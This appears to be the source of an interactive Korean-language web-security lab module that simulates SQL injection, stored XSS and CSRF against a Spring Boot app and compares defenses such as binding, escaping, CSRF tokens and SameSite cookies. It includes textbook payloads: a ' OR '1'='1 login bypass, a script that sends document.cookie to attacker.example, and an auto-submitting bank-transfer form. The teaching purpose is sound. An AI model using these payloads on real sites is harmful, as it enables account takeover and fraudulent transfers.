Lab.register({
  id: 'webattack', nav: '웹 공격 세 가지', cat: '인증', mode: 'step',
  title: '입력값을 그대로 믿으면 생기는 일',
  why: '사용자 입력을 SQL 문자열이나 HTML에 그대로 이어 붙이면 입력이 값이 아니라 명령이나 스크립트로 해석되고, 쿠키만으로 로그인을 확인하면 다른 사이트에서 일으킨 요청도 본인 요청처럼 처리된다. 파라미터 바인딩과 출력 이스케이프는 입력을 값과 글자로만 다루게 하고, CSRF 토큰은 브라우저가 자동으로 붙이지 않는 값을 요구해 요청이 그 사이트의 화면에서 나왔는지 확인한다. 쿠키의 SameSite 속성은 다른 사이트에서 시작된 요청에 브라우저가 쿠키를 붙이지 않게 하는 것으로, CSRF 토큰을 대신하지 않고 함께 쓰는 보조 방어다.',
  use: 'PreparedStatement, MyBatis의 #{} 바인딩, Thymeleaf의 th:text처럼 이스케이프하는 출력, 스프링 시큐리티의 CSRF 보호(기본으로 켜져 있어 POST 같은 요청에 CSRF 토큰을 요구한다)가 이 방어를 맡고, 세션 쿠키의 SameSite=Lax는 그 위에 겹쳐 두는 설정이다. MyBatis의 ${}나 th:utext에 사용자 입력을 넣는 곳에서 구멍이 생긴다. 쿠키 대신 Authorization 헤더로 토큰을 보내는 API는 브라우저가 토큰을 자동으로 붙이지 않아 CSRF 보호를 끄기도 한다.',
  intro: 'SQL Injection, XSS, CSRF는 원리가 서로 다릅니다. 하나는 입력이 SQL의 일부가 되고, 하나는 입력이 다른 사용자 브라우저에서 스크립트로 실행되고, 하나는 로그인된 사용자의 브라우저가 대신 요청을 보내게 됩니다. CSRF는 스프링 시큐리티가 기본으로 하는 CSRF 토큰 검사로 막고, 쿠키의 SameSite는 함께 쓰는 보조 방어로 비교합니다.',
  terms: ['SQL Injection', 'XSS(크로스 사이트 스크립팅)', 'CSRF(사이트 간 요청 위조)', '스프링 시큐리티의 CSRF 보호(CsrfFilter)', 'HttpOnly, Secure, SameSite', '쿠키'], ranks: ['websec', 'auth'],
  controls: [
    { id: 'atk', label: '공격 종류', type: 'select', value: 'sqli', options: [['sqli', 'SQL Injection'], ['xss', 'XSS (저장형)'], ['csrf', 'CSRF']] },
    { id: 'd1', label: '방어', type: 'select', value: 'none', options: [['none', '없음 (문자열을 이어 붙여 SQL 생성)'], ['bind', '파라미터 바인딩 (PreparedStatement)']], show: function (c) { return c.atk === 'sqli'; } },
    { id: 'd2', label: '방어', type: 'select', value: 'none', options: [['none', '없음 (입력을 그대로 화면에 출력, 세션 쿠키의 HttpOnly도 끔)'], ['escape', '출력할 때 이스케이프'], ['httponly', '세션 쿠키에 HttpOnly만 (스프링 부트 기본)']], show: function (c) { return c.atk === 'xss'; } },
    { id: 'd3', label: '방어', type: 'select', value: 'none', options: [['none', '없음 (CSRF 보호를 끄고, 세션 쿠키가 SameSite=None)'], ['token', 'CSRF 토큰 검증 (스프링 시큐리티 기본)'], ['samesite', '세션 쿠키에 SameSite=Lax만 (CSRF 보호는 끔)']], show: function (c) { return c.atk === 'csrf'; } },
  ],
  presets: [
    { t: '처음 설정으로', q: '방어 없이 문자열을 이어 붙여 SQL을 만든 곳에 SQL Injection 공격이 들어오면 어떻게 되나', d: 'SQL Injection, 방어 없음. 비밀번호 없이 로그인됩니다.', v: { atk: 'sqli', d1: 'none', d2: 'none', d3: 'none' } },
    { t: '파라미터 바인딩', q: 'SQL Injection인데 PreparedStatement 파라미터 바인딩으로 SQL을 만들면', d: '입력이 SQL 문법이 아닌 값으로만 다뤄집니다.', v: { atk: 'sqli', d1: 'bind', d2: 'none', d3: 'none' } },
    { t: 'XSS, 방어 없음', q: '공격 종류를 저장형 XSS로 바꾸고 입력을 그대로 화면에 출력하면', d: '댓글에 넣은 스크립트가 다른 사용자 브라우저에서 실행됩니다.', v: { atk: 'xss', d1: 'none', d2: 'none', d3: 'none' } },
    { t: 'XSS, 출력 이스케이프', q: '저장형 XSS인데 출력할 때 이스케이프하면', d: '스크립트가 글자로만 보입니다.', v: { atk: 'xss', d1: 'none', d2: 'escape', d3: 'none' } },
    { t: 'XSS, HttpOnly만', q: '저장형 XSS인데 세션 쿠키에 HttpOnly만 설정하면', d: '쿠키는 못 훔치지만 스크립트는 여전히 실행됩니다.', v: { atk: 'xss', d1: 'none', d2: 'httponly', d3: 'none' } },
    { t: 'CSRF, 방어 없음', q: '세션 쿠키가 SameSite=None인 사이트에 CSRF 공격이 들어오면', d: '다른 사이트를 열었을 뿐인데 내 계정으로 요청이 나갑니다.', v: { atk: 'csrf', d1: 'none', d2: 'none', d3: 'none' } },
    { t: 'CSRF, CSRF 토큰', q: 'CSRF인데 스프링 시큐리티의 CSRF 보호(기본으로 켜져 있음)를 끄지 않으면', d: '쿠키는 붙어 와도 _csrf 값이 없는 요청을 403으로 거절합니다.', v: { atk: 'csrf', d1: 'none', d2: 'none', d3: 'token' } },
    { t: 'CSRF, SameSite=Lax만', q: 'CSRF 보호를 끈 채 세션 쿠키에 SameSite=Lax만 설정하면', d: '이 POST에는 브라우저가 쿠키를 붙이지 않아 막힙니다. 서버의 검사가 아니라 브라우저에 기댄 보조 방어입니다.', v: { atk: 'csrf', d1: 'none', d2: 'none', d3: 'samesite' } },
  ],
  code: function (c) {
    if (c.atk === 'sqli') return c.d1 === 'none' ? '// 입력을 문자열로 이어 붙인다 (메서드 안의 줄만 보임. 클래스·메서드 선언, import, email·password·statement의 선언은 생략)\nString sql = "SELECT * FROM member WHERE email = \'" + email\n           + "\' AND password = \'" + password + "\'";\nResultSet rs = statement.executeQuery(sql);' : '// 자리 표시자(?)를 쓰고 값은 따로 넘긴다 (메서드 안의 줄만 보임. 클래스·메서드 선언, import, email·password·connection의 선언은 생략)\nString sql = "SELECT * FROM member WHERE email = ? AND password = ?";\nPreparedStatement ps = connection.prepareStatement(sql);\nps.setString(1, email);\nps.setString(2, password);\nResultSet rs = ps.executeQuery();\n\n// JPA의 파라미터 바인딩, MyBatis의 #{}도 내부적으로 이 방식이다';
    if (c.atk === 'xss') return (c.d2 === 'escape' ? '<!-- Thymeleaf: th:text는 자동으로 이스케이프한다 -->\n<p th:text="${comment.content}"></p>\n\n<!-- < 는 &lt; 로, > 는 &gt; 로 바뀌어 출력된다 -->' : '<!-- 입력을 HTML로 그대로 출력한다 -->\n<p th:utext="${comment.content}"></p>') + (c.d2 === 'httponly' ? '\n\n# 세션 쿠키 설정 (스프링 부트의 기본값)\nserver.servlet.session.cookie.http-only=true' : c.d2 === 'escape' ? '\n\n# 세션 쿠키 설정 (이스케이프만 비교하려고 HttpOnly를 끔)\nserver.servlet.session.cookie.http-only=false' : '\n\n# 세션 쿠키 설정 (스프링 부트는 기본으로 HttpOnly를 붙인다)\nserver.servlet.session.cookie.http-only=false');
    return c.d3 === 'token' ? '// 보안 설정 클래스의 본문만 보임 (클래스 선언과 import는 생략)\n@Bean\nSecurityFilterChain filterChain(HttpSecurity http) throws Exception {\n    http.authorizeHttpRequests(auth -> auth.anyRequest().authenticated())\n        .formLogin(Customizer.withDefaults());\n    // csrf(...)를 따로 적지 않으면 CSRF 보호가 켜진 채다(스프링 시큐리티 기본).\n    // POST 같은 요청에 _csrf 값이 없거나 틀리면 CsrfFilter가 403으로 거절한다.\n    return http.build();\n}\n\n<!-- 이체 화면 (Thymeleaf). th:action을 쓴 POST 폼에는 숨은 입력 _csrf가 자동으로 들어간다 -->\n<form method="post" th:action="@{/transfer}">\n    <!-- 보내지는 HTML: <input type="hidden" name="_csrf" value="(세션마다 다른 값)"> -->\n</form>\n\n# 세션 쿠키 설정 (방어 없음과 같게 두어, 쿠키가 붙어 와도 막히는지 본다)\nserver.servlet.session.cookie.same-site=none\nserver.servlet.session.cookie.secure=true' : '// 컨트롤러 클래스의 본문만 보임 (클래스 선언과 import는 생략)\n@PostMapping("/transfer")\nvoid transfer(@RequestParam String to, @RequestParam long amount) {\n    // 세션 쿠키로 로그인 사용자를 확인하고 이체한다\n}' + (c.d3 === 'samesite' ? '\n\n// CSRF 보호를 끈 상태: http.csrf(csrf -> csrf.disable())\n\n# 세션 쿠키 설정 (브라우저가 다른 사이트에서 시작된 POST에 이 쿠키를 붙이지 않게 한다)\nserver.servlet.session.cookie.same-site=lax' : '\n\n// CSRF 검증 없음: http.csrf(csrf -> csrf.disable())\n\n# 세션 쿠키 설정\n# SameSite=None은 Secure와 함께 써야 한다\nserver.servlet.session.cookie.same-site=none\nserver.servlet.session.cookie.secure=true');
  },
  label: function (c) { return { sqli: 'SQL Injection · ' + (c.d1 === 'none' ? '방어 없음' : '바인딩'), xss: 'XSS · ' + { none: '방어 없음', escape: '이스케이프', httponly: 'HttpOnly만' }[c.d2], csrf: 'CSRF · ' + { none: '방어 없음', samesite: 'SameSite=Lax만', token: 'CSRF 토큰' }[c.d3] }[c.atk]; },
  columns: ['공격 결과', '피해', '막은 지점'],
  simulate: function (c) {
    var ev = [], sum = [], box = [], res, harm, where = '-';
    function push(s, k) { ev.push({ s: s, k: k, snap: { box: box.slice() } }); }
    if (c.atk === 'sqli') {
      box.push(['공격자가 로그인 폼에 넣은 값', "이메일: admin@shop.example\n비밀번호: ' OR '1'='1"]);
      push("공격자가 비밀번호 칸에 ' OR '1'='1 을 입력합니다. 작은따옴표로 문자열을 일찍 닫고 그 뒤에 SQL 조건을 덧붙이려는 의도입니다.", '');
      if (c.d1 === 'none') {
        box.push(['서버가 만든 SQL', "SELECT * FROM member\n WHERE email = 'admin@shop.example'\n   AND password = '' OR '1'='1'"]);
        push("서버가 입력을 SQL 문자열에 그대로 이어 붙였습니다. 입력의 작은따옴표가 SQL의 문자열을 닫아 버리고, 뒤의 OR '1'='1' 이 SQL 문법의 일부가 됐습니다.", 'bad');
        box.push(['DB의 실행 결과', "조건이 항상 참 → 회원 행이 모두 반환됨\n→ 비밀번호를 몰라도 로그인 성공"]);
        push("AND가 OR보다 먼저 묶이므로 조건은 (email = ... AND password = '') OR '1'='1' 이 됩니다. '1'='1'은 언제나 참이라 WHERE 조건 전체가 참이 되고, 회원 행이 모두 조회됩니다. 서버는 행이 있으므로 로그인에 성공했다고 판단합니다.", 'bad');
        res = '성공'; harm = '비밀번호 없이 로그인 (다른 데이터 조회도 가능)';
        sum.push('입력값이 "값"이 아니라 "SQL 문법"으로 해석된 것이 원인입니다. 같은 방법으로 UNION을 덧붙여 다른 테이블의 데이터까지 조회하게 만들 수도 있습니다. 세미콜론 뒤에 DELETE 같은 문장을 하나 더 붙이는 공격이 통하는지는 드라이버와 DB에 따라 다릅니다. 예를 들어 MySQL Connector/J는 기본 설정(allowMultiQueries=false)에서 여러 문장을 한 번에 실행하지 않아 막히지만, 여러 문장을 한 번에 실행하는 드라이버나 설정에서는 통할 수 있습니다.');
      } else {
        box.push(['DB가 받은 SQL (MySQL Connector/J 기본 설정)', "SELECT * FROM member\n WHERE email = 'admin@shop.example'\n   AND password = ''' OR ''1''=''1'"]);
        push("PreparedStatement에 넘긴 값은 SQL 문법이 아니라 값으로만 들어갑니다. 이 실습의 드라이버(MySQL Connector/J)는 기본 설정에서 값을 작은따옴표로 감싼 문자열 하나로 만들어 SQL에 넣고, 값 안의 작은따옴표는 두 번 겹쳐 적어('') 글자로 남깁니다. 그래서 입력의 작은따옴표가 SQL의 문자열을 닫지 못합니다. 접속 설정에 useServerPrepStmts=true를 주면 드라이버가 SQL 틀과 값을 따로 보내고, DB가 틀을 먼저 해석한 뒤 값을 넣습니다. 어느 쪽이든 값 안의 글자는 SQL 문법으로 해석되지 않습니다.", 'good');
        box.push(['DB의 실행 결과', "password 컬럼이 문자열 ' OR '1'='1 과 같은 행을 찾음\n→ 0건 → 로그인 실패"]);
        push("DB는 비밀번호가 글자 그대로 ' OR '1'='1 인 회원을 찾습니다. 그런 회원은 없으므로 로그인에 실패합니다.", 'good');
        res = '실패'; harm = '없음'; where = '파라미터 바인딩';
        sum.push('파라미터 바인딩은 SQL의 구조와 값을 분리합니다. 입력을 검사하거나 따옴표를 지우는 식의 대응보다 근본적인 해법입니다. MyBatis에서 ${}는 문자열을 그대로 끼워 넣으므로 같은 문제가 생기고, #{}를 써야 합니다.');
      }
    }
    if (c.atk === 'xss') {
      box.push(['공격자가 남긴 댓글', "<script>\n  fetch('https://attacker.example/c?v=' + document.cookie)\n</script>"]);
      push('공격자가 게시판 댓글에 스크립트 태그를 써넣습니다. 서버는 이것을 댓글 내용으로 DB에 저장합니다.', '');
      if (c.d2 === 'escape') {
        box.push(['피해자 브라우저가 받은 HTML', "<p>&lt;script&gt; fetch(...) &lt;/script&gt;</p>"]);
        push('다른 사용자가 그 게시글을 엽니다. 서버가 댓글을 출력할 때 < 와 > 를 &lt; &gt; 로 바꿨습니다. 브라우저는 이것을 태그가 아니라 글자로 보여 줍니다.', 'good');
        box.push(['피해자 브라우저에서 일어난 일', '스크립트가 실행되지 않음. 화면에 코드가 글자로 보일 뿐']);
        push('스크립트는 실행되지 않습니다.', 'good'); res = '실패'; harm = '없음'; where = '출력 이스케이프';
        sum.push('사용자가 입력한 내용을 화면에 내보낼 때 HTML로 해석되지 않도록 바꾸는 것이 기본 방어입니다. 템플릿 엔진과 프론트 프레임워크는 기본으로 이스케이프하므로, 그 기능을 끄는 출력 방식(th:utext, innerHTML 등)을 쓸 때 주의해야 합니다.');
      } else {
        box.push(['피해자 브라우저가 받은 HTML', "<p><script> fetch('https://attacker.example/c?v=' + document.cookie) </script></p>"]);
        push('다른 사용자가 그 게시글을 엽니다. 서버가 댓글을 HTML에 그대로 넣어 보냈습니다. 브라우저는 이것이 댓글인지 사이트가 넣은 스크립트인지 구별하지 못하고 실행합니다.', 'bad');
        if (c.d2 === 'none') { box.push(['피해자 브라우저에서 일어난 일', '스크립트 실행 → document.cookie의 세션 ID가 공격자 서버로 전송됨']); push('스크립트가 피해자의 세션 쿠키를 읽어 공격자 서버로 보냅니다. 공격자는 그 세션 ID로 피해자인 척 로그인된 상태가 됩니다.', 'bad'); res = '성공'; harm = '세션 탈취 (계정 도용)'; sum.push('XSS는 공격자의 스크립트가 피해자의 브라우저에서, 그 사이트의 권한으로 실행되는 공격입니다.'); sum.push('스프링 부트는 세션 쿠키(JSESSIONID)에 HttpOnly를 기본으로 붙이므로, 기본 설정이라면 스크립트가 세션 ID를 읽지 못합니다. 이 "방어 없음"은 그것을 끈(http-only=false) 상태입니다.'); }
        else { box.push(['피해자 브라우저에서 일어난 일', '스크립트 실행 → document.cookie에 세션 쿠키가 보이지 않음 (HttpOnly)\n하지만 스크립트는 이 페이지에서 무엇이든 할 수 있음']); push('HttpOnly 쿠키는 스크립트에서 읽을 수 없어서 세션 ID는 빠져나가지 않습니다. 그러나 스크립트 자체는 실행됐으므로, 피해자의 이름으로 글을 쓰거나 화면을 바꾸는 요청을 그 자리에서 보낼 수 있습니다.', 'bad'); res = '일부 성공'; harm = '쿠키는 지켰지만 피해자 권한으로 요청 가능'; where = 'HttpOnly (쿠키 읽기만 막음)'; sum.push('HttpOnly는 피해를 줄이는 보조 수단일 뿐 XSS 자체를 막지 못합니다. 출력 이스케이프와 함께 써야 합니다. 스프링 부트는 세션 쿠키에 HttpOnly를 기본으로 붙입니다.'); }
      }
    }
    if (c.atk === 'csrf') {
      box.push(['피해자의 상태', 'bank.example에 로그인돼 있음 (브라우저에 세션 쿠키 보관' + (c.d3 === 'samesite' ? ', 쿠키 속성 SameSite=Lax' : ', 쿠키 속성 SameSite=None') + ')']);
      push('피해자는 은행 사이트에 로그인한 채로 다른 탭에서 공격자가 만든 사이트를 엽니다.', '');
      box.push(['공격자 사이트에 숨겨진 폼', '<form action="https://bank.example/transfer" method="post">\n  <input name="to" value="공격자 계좌">\n  <input name="amount" value="1000000">\n</form>\n<script>document.forms[0].submit()</script>']);
      push('그 페이지에는 은행의 이체 주소로 보내는 폼이 숨어 있고, 열자마자 자동으로 제출됩니다. 요청을 보내는 것은 공격자가 아니라 피해자의 브라우저입니다.', '');
      if (c.d3 === 'samesite') { box.push(['bank.example이 받은 요청', 'POST /transfer\n(세션 쿠키 없음: 브라우저가 붙이지 않음)\n→ 로그인하지 않은 요청 → 로그인 화면으로 돌려보냄, 이체 안 됨']); push('세션 쿠키에 SameSite=Lax가 설정돼 있습니다. 브라우저는 다른 사이트에서 시작된 POST 요청에는 이 쿠키를 붙이지 않습니다. 은행 서버는 로그인하지 않은 요청으로 보고 로그인 화면으로 돌려보냅니다. 이체는 실행되지 않습니다. 다만 막은 것은 브라우저이고, CSRF 보호를 끈 서버 쪽에는 아무 검사도 없습니다.', 'good'); res = '실패'; harm = '없음'; where = 'SameSite 쿠키 (브라우저 쪽 보조 방어)'; sum.push('SameSite=Lax는 다른 사이트에서 보낸 POST에 쿠키가 붙지 않게 해서 이번 요청을 막았습니다. 그러나 서버는 CSRF 보호를 끈 상태라, 세션 쿠키가 붙어 오기만 하면 어디서 시작된 요청이든 그대로 이체합니다.'); sum.push('Lax는 다른 사이트에서 링크로 넘어가는 GET에는 쿠키를 붙이므로 GET으로 상태를 바꾸는 주소는 막지 못합니다. 같은 등록 도메인의 다른 서브도메인(예: blog.bank.example)에서 보낸 요청도 같은 사이트로 보아 쿠키를 붙입니다. 그래서 OWASP CSRF Prevention Cheat Sheet와 스프링 시큐리티 문서는 SameSite를 CSRF 토큰을 대신하는 것이 아니라 함께 쓰는 보조 방어(defense in depth)로 둡니다. 기본 방어는 스프링 시큐리티가 기본으로 켜 두는 CSRF 토큰 검사입니다.'); sum.push('크로미움 계열 브라우저는 SameSite를 지정하지 않은 쿠키도 Lax처럼 다루지만(발급 직후 2분가량은 예외로 붙습니다), 명시해 두는 것이 안전합니다.'); }
      else if (c.d3 === 'token') { box.push(['bank.example이 받은 요청', 'POST /transfer\nCookie: 세션 ID (자동으로 붙음)\n_csrf: 없음\n→ CsrfFilter가 403으로 거절 (이체 메서드까지 가지 않음)']); push('이 세션 쿠키는 SameSite=None이라 브라우저가 쿠키를 붙여 보냈습니다. 그러나 스프링 시큐리티의 CsrfFilter는 쿠키와 따로, 은행 화면의 폼에 심어 둔 _csrf 값을 요구합니다. 공격자는 피해자 세션에 맞는 그 값을 알 수 없어 넣지 못했고, 서버가 403으로 거절합니다. 이체 메서드는 실행되지 않습니다.', 'good'); res = '실패'; harm = '없음'; where = 'CSRF 토큰 검증 (스프링 시큐리티 CsrfFilter)'; sum.push('CSRF 토큰은 "이 요청이 우리 사이트의 화면에서 시작됐는가"를 서버가 확인하는 방어입니다. 쿠키는 브라우저가 자동으로 붙이지만 폼의 숨은 입력이나 요청 헤더에 넣는 토큰은 그렇지 않다는 점을 이용합니다. 스프링 시큐리티는 이 검사를 기본으로 켜 두므로, 쿠키로 로그인을 유지하는 사이트에서는 끄지 않는 것이 기본 방어입니다.'); sum.push('세션 쿠키에 SameSite=Lax를 함께 두면 브라우저 쪽에서 한 겹 더 막습니다. 이번에는 쿠키가 붙어 왔는데도 토큰 검사만으로 막혔습니다.'); }
      else { box.push(['bank.example이 받은 요청', 'POST /transfer\nCookie: 세션 ID (브라우저가 자동으로 붙임)\nto=공격자 계좌, amount=1000000\n→ 정상 요청으로 판단 → 이체 실행']); push('이 세션 쿠키는 다른 사이트에서 보낸 요청에도 붙도록(SameSite=None) 설정돼 있습니다. 브라우저는 bank.example로 가는 요청에 세션 쿠키를 자동으로 붙입니다. CSRF 보호를 끈 은행 서버 입장에서는 로그인한 사용자가 보낸 정상적인 이체 요청과 구별할 수 없습니다. 이체가 실행됩니다.', 'bad'); res = '성공'; harm = '피해자 계좌에서 이체 실행'; sum.push('CSRF는 쿠키가 요청에 자동으로 붙는다는 점을 악용합니다. 공격자는 쿠키 값을 훔치지 않고도, 피해자의 브라우저가 대신 요청을 보내게 만듭니다. 스프링 시큐리티는 CSRF 보호를 기본으로 켜 두지만, 이 서버는 csrf.disable()로 꺼 두었습니다.'); }
      if (c.d3 !== 'none') sum.push('인증 정보를 쿠키가 아니라 Authorization 헤더로 보내는 API(JWT 등)는 브라우저가 자동으로 붙여 주지 않으므로 CSRF의 대상이 되기 어렵습니다. 그래서 그런 API 서버에서는 CSRF 보호를 끄기도 합니다.');
    }
    return { events: ev, summary: sum, row: [res, harm, where] };
  },
  render: function (v, sim, t, H, shown) {
    var last = shown[shown.length - 1], box = last ? last.snap.box : [];
    if (!box.length) { H.text(v, '실행을 누르면 공격 과정을 단계별로 보여 줍니다.'); return; }
    box.forEach(function (b, i) { H.title(v, b[0]); var p = H.el('pre', 'code', b[1]); if (i === box.length - 1) p.style.borderColor = 'var(--busy-edge)'; v.appendChild(p); });
  },
  // 그림: 공격자의 입력이 서버를 거쳐 어떤 결과가 되는지 세 칸을 위에서 아래로 잇는다.
  draw: function (P, sim, shown) {
    var last = shown[shown.length - 1], box = last ? last.snap.box : [], n = box.length, k = last ? last.k : '';
    P.size(680, 404);
    for (var i = 0; i < 3; i++) {
      var b = box[i], lines = b ? b[1].split('\n').slice(0, 4) : [' '];
      P.box('bx' + i, 16, 16 + i * 112, 648, 98, { cls: !b ? 'ghost' : i === n - 1 ? (k === 'bad' ? 'bad' : k === 'good' ? 'good' : 'hot') : 'plain', title: b ? b[0] : ['공격자가 넣는 값', '서버가 그것으로 만든 것', '결과'][i], sub: lines, mono: !!b });
      if (i && b) P.arrow('ar' + i, 'bx' + (i - 1) + ':b:0.08', 'bx' + i + ':t:0.08');
    }
    P.box('res', 16, 352, 648, 36, { cls: n < 3 ? 'ghost' : k === 'bad' ? 'bad' : 'good', title: '공격 결과', right: n < 3 ? '진행 중' : k === 'bad' ? '공격 성공' : '막음' });
    P.note('위에서 아래로 진행합니다. 공격자가 넣은 값이 가운데에서 어떻게 다뤄지느냐에 따라 맨 아래 결과가 갈립니다. 줄이 길면 잘려 보이므로 전체 내용은 오른쪽 화면에서 확인하세요.');
  },
  assume: '세 공격 모두 원리를 보이기 위한 교과서적인 예이며, OWASP의 설명과 스프링 시큐리티 문서의 방어 방식을 따랐습니다. 비밀번호를 SQL에서 직접 비교하는 로그인 코드는 SQL Injection을 설명하기 위한 것으로, 실제로는 비밀번호를 해시로 저장하고 애플리케이션에서 검증합니다. 방어는 한 가지만 켠 상태를 비교했지만 실무에서는 여러 방어를 겹쳐 씁니다. 여덟 가지 조합 모두 실제 프로그램으로 실행해 대조했습니다. 서버는 스프링 부트 4.1.1, 스프링 시큐리티 7.1.1, Thymeleaf 3.1.5로 띄웠고, 코드 칸의 코드(SQL을 만드는 줄, 템플릿의 th:utext와 th:text 줄, filterChain, 이체 메서드, 세션 쿠키 설정)를 실습 파일에서 그대로 뽑아 넣었습니다. DB는 MySQL 8.4와 MySQL Connector/J 9.7.0, 브라우저는 이 컴퓨터의 Chrome 158(창 없이 실행)이고, 화면의 이름(shop.example, bank.example, attacker.example)은 Chrome이 이 컴퓨터에 띄운 시험 서버로 연결하게 했습니다(https, 자체 서명 인증서). 공격은 이 실습을 위해 띄운 시험 서버에만 보냈습니다. SQL Injection은 화면의 값을 로그인 폼의 POST로 보냈습니다. 문자열을 이어 붙인 코드는 회원 2명이 모두 조회되어 로그인에 성공했고, MySQL이 받은 SQL은 단계의 상자와 같았습니다. PreparedStatement는 0행이었고, MySQL이 받은 SQL에는 값의 작은따옴표가 두 번 겹쳐 적혀 있었습니다(Connector/J 기본 설정). useServerPrepStmts=true에서는 틀(?)을 먼저 준비하고 값을 따로 실행했습니다(MySQL의 performance_schema에서 확인). UNION을 덧붙인 값은 다른 테이블의 값을 로그인 결과로 꺼냈고, 세미콜론 뒤에 DELETE를 붙인 값은 기본 설정에서는 문법 오류로 실행되지 않았지만 allowMultiQueries=true에서는 회원 행을 모두 지웠습니다. XSS는 공격자 계정으로 화면의 댓글을 저장한 뒤 피해자 계정으로 게시글을 열었습니다. th:utext는 스크립트를 그대로 내보내 실행했고, 공격자 서버(attacker.example)가 받은 세션 ID로 게시판에 요청하면 피해자 계정으로 처리됐습니다. th:text는 <, >, 작은따옴표를 &lt;, &gt;, &#39;로 바꿔 내보내 스크립트가 실행되지 않았습니다. 스프링 부트는 세션 쿠키에 HttpOnly를 기본으로 붙이므로(쿠키 설정 없이 띄운 서버에서 확인), 방어 없음과 이스케이프만 켠 조합은 http-only=false로 띄웠습니다. HttpOnly가 있으면 스크립트는 실행됐지만 document.cookie가 비어 공격자 서버에 세션 ID가 가지 않았고, 같은 페이지의 _csrf 값을 읽어 피해자 이름으로 댓글을 쓰는 스크립트(화면에 없는 덧붙인 확인)는 성공했습니다. CSRF는 피해자로 bank.example에 로그인한 뒤 attacker.example의 페이지(단계 상자의 폼 그대로)를 열었습니다. SameSite=None 쿠키는 자동 제출된 POST에 붙었고, CSRF 보호를 끈 서버는 그대로 이체했습니다. CSRF 보호를 끄지 않은 서버는 쿠키가 붙었어도 _csrf 값이 없는 POST를 403으로 거절해 이체 메서드가 실행되지 않았고, th:action을 쓴 이체 화면의 폼에는 _csrf 숨은 입력이 들어가 그 폼의 POST는 이체됐습니다. SameSite=Lax 쿠키는 그 POST에 붙지 않았고 서버는 로그인 화면으로 돌려보냈습니다(302). 이때 서버가 쿠키 없이 온 요청에 새 세션 쿠키를 내려 주어 피해자의 브라우저는 로그아웃된 상태가 됐는데, 화면은 이를 다루지 않습니다. 요약에 적은 것도 실행했습니다. Lax 쿠키는 다른 사이트에서 링크로 넘어간 GET과, 같은 사이트의 다른 서브도메인(blog.bank.example)에서 자동 제출한 POST에는 붙었습니다. SameSite를 지정하지 않은 쿠키는 로그인 직후에는 붙고 2분이 지난 뒤(130초가 지난 뒤)에는 붙지 않았습니다. SameSite=None인데 Secure가 없는 쿠키는 Chrome이 받지 않아 로그인이 유지되지 않았습니다(이 확인만 http로 띄운 서버. https 요청의 세션 쿠키에는 Tomcat이 Secure를 스스로 붙였습니다). 브라우저 쪽 동작은 Chrome 158에서만 확인했고 다른 브라우저는 실행하지 않았습니다. 화면에 없는 시험용 부분은 이렇습니다. SQL Injection 서버는 스프링 시큐리티의 로그인을 쓰지 않고 폼의 POST를 그대로 받았고, 게시판 서버는 로그인을 요구하고 스프링 시큐리티의 기본 CSRF 보호를 켰으며, 이체 메서드에는 누가 얼마를 보냈는지 적는 줄 하나를 더했습니다. 화면의 attacker.example 주소는 시험 서버로 연결했을 뿐 그대로 썼습니다. CSRF 토큰을 기본 방어로, SameSite를 함께 쓰는 보조 방어로 둔 것은 OWASP CSRF Prevention Cheat Sheet와 스프링 시큐리티 문서(Cross Site Request Forgery)를 따랐습니다. JPA와 MyBatis의 바인딩, Authorization 헤더로 토큰을 보내는 API는 실행하지 않았습니다.',
});
